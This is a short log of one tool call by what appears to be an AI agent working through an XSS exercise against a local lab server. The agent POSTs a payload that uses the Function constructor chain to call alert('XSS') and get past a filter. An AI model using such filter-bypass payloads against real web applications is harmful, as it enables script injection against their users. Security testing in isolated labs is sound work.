# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if Function constructor bypasses broken alert","directly_call_identifier":"try_constructor_chain_alert","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=(function(){return this.constructor.constructor('return alert')()})().call(this,'XSS')","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32794/page"}}
```

